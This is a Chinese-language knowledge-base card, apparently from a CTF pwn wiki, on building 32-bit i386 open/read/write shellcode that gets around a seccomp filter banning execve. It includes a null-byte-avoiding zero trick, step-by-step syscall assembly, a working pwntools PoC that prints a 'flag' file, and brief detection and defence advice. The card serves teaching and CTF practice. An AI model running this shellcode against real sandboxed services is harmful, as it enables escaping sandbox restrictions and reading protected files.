---
id: binary-pwn-sandbox-escape-seccomp-i386-open-read-write-shellcode-push-dec-zero
title: seccomp 禁 execve 的 32 位 open/read/write shellcode：push 1 + dec byte ptr [esp] 现造 0 值
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: seccomp-i386-open-read-write-shellcode
tags:
- pwn
- shellcode
- seccomp
- syscall
- open-read-write
- i386
- int-0x80
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:48:21+08:00'
  notes: 已对照原文文字核对：prctl/seccomp 禁 execve、push 1; dec byte ptr [esp] 造 0、open(5)/read(3)/write(4) 号与 ebx/ecx/edx 约定、push 0x67616c66 压 flag、0x30 长度、pwntools asm 示例均一致。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-seccomp-i386-open-read-write-shellcode-push-dec-zero/
draft: false
kb_aliases:
- seccomp 下的 open/read/write shellcode
- 32 位 open/read/write ORW shellcode
- push 1 后 dec byte ptr [esp] 造零
- int 0x80 读 flag shellcode
---

## 一句话结论

当程序直接执行用户输入的 shellcode、但用 seccomp 禁掉了 `execve`（`system("/bin/sh")` 拿不到 shell）时，可以用 32 位 `int 0x80` 依次调 `open("flag",0)`、`read(fd,buf,0x30)`、`write(1,buf,0x30)` 把目标文件打印出来；没有现成 0 值时，用 `push 1; dec byte ptr [esp]` 在栈顶就地造 0（同时避免 shellcode 里出现空字节）。

## 原理

- seccomp 只放行 `open/read/write`（或至少禁 `execve`）时，任何 execve/`/bin/sh` 类 shellcode 都会被过滤器杀掉；但程序本身仍会跳进读入的 shellcode，于是可以不再拿 shell，直接在同一进程里用被放行的系统调用读文件并输出。
- i386 系统调用约定：调用号在 `eax`（`open`=5、`read`=3、`write`=4），参数依次在 `ebx`/`ecx`/`edx`，`int 0x80` 触发。`open("flag", O_RDONLY=0)` 需要 `ebx` 指向 `"flag\0"`、`ecx=0`、`edx=0`。
- 没有现成 0 值又要避免空字节时：`push 1; dec byte ptr [esp]`（机器码 `6a 01 fe 0c 24`）把栈顶的 1 就地减成 0；`push 0x67616c66` 把 `"flag"` 压栈后 `mov ebx, esp` 即得路径指针。
- `open` 的返回值（fd）在 `eax`，`mov ebx, eax` 后直接作为 `read` 的第一参数；`mov ecx, esp` 把读缓冲放到栈上，`mov dl, 0x30` 设长度；`read` 返回后 `mov al, 4; mov bl, 1; mov dl, 0x30; int 0x80` 即 `write(1, buf, 0x30)` 把内容打到 stdout。
- 全程只用 5/3/4 号系统调用，绕过 seccomp 对 execve 的封禁；字符串和长度都在寄存器/栈上现场拼出，shellcode 简短，也便于塞进很小的输入缓冲区。

## 触发条件

- 32 位 Linux 程序读入用户输入并直接执行（跳转到输入缓冲区或把它当函数调用），可写入 shellcode。
- 程序用 prctl/seccomp 限制 syscall：放行 open/read/write 但封禁 execve（或只封 execve）。
- 目标文件路径可猜（常见为当前目录下的 `flag`）。

## 利用步骤

1. 用 `seccomp-tools dump ./chall` 或读反汇编确认 seccomp 白名单，确认开放/被禁的 syscall。
2. 构造 `open`：`push 1; dec byte ptr [esp]` 得栈顶 0；`push 0x67616c66`（`"flag"`）；`mov ebx, esp`；`xor ecx, ecx; xor edx, edx; xor eax, eax; mov al, 5; int 0x80`。
3. 构造 `read`：`mov ebx, eax`；`xor eax, eax; mov al, 3`；`mov ecx, esp`；`mov dl, 0x30`；`int 0x80`。
4. 构造 `write`：`mov al, 4`；`mov bl, 1`；`mov dl, 0x30`；`int 0x80`，把读到的内容打到 stdout。
5. 用 pwntools `asm()` 汇编后作为 shellcode 发送；如输入长度有限，可省去 xor 之类指令或用别的零值构造技巧压缩长度。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')

sc  = asm('push 1; dec byte ptr [esp]; push 0x67616c66; mov ebx, esp;'
          'xor ecx, ecx; xor edx, edx; xor eax, eax; mov al, 5; int 0x80;'    # open("flag", 0)
          'mov ebx, eax; xor eax, eax; mov al, 3; mov ecx, esp; mov dl, 0x30; int 0x80;'  # read(fd, esp, 0x30)
          'mov al, 4; mov bl, 1; mov dl, 0x30; int 0x80')                       # write(1, esp, 0x30)

p = process('./chall')   # 程序：读入 shellcode 后跳去执行
p.send(sc)
print(p.recvall(timeout=2))
```

等价伪代码：`fp = open("flag",0); read(fp,buf,0x30); write(1,buf,0x30)`。

## 变体与关联

- 变体：没有 `open` 用 `openat`；没有 `read` 用 `sendfile`/`preadv`；没有 `write` 用 `writev`；无 `open` 无 `write` 等见同路径的 ORW 缺 syscall 系列卡。
- 变体：零值也可用 `xor ecx,ecx`/`cdq`（edx 清 0）等；若允许空字节可直接 `push 0`。
- 关联：[[binary-pwn-sandbox-escape-minimal-shellcode-byte-budget-nul-free-scanf-badchar]]（最小 shellcode 预算与无 NULL 变体）、[[binary-pwn-sandbox-escape-alpha3-visible-shellcode-seccomp-orw]]（可见字符过滤下的 ORW）、[[binary-pwn-prctl-seccomp-rule-stack-overflow-open-bypass-orw]]（覆写 BPF 规则放行 open）、[[binary-pwn-stack-ret2syscall-32bit]]。

## 检测与防御

- 防御：seccomp 使用默认拒绝的白名单，把 open/openat/read/write 也按需收紧；W^X（禁止 RWX 页）、不执行用户可控的输入缓冲区；用 seccomp-tools/审计脚本核查过滤器规则。
- 检测：进程出现 `open` → `read` → `write(stdout)` 的短 syscall 序列（尤其来自刚被读入数据的可执行页）；seccomp 日志中大量被拒的 execve 紧接 open/read/write；对可疑输入用反汇编/沙箱动态分析。
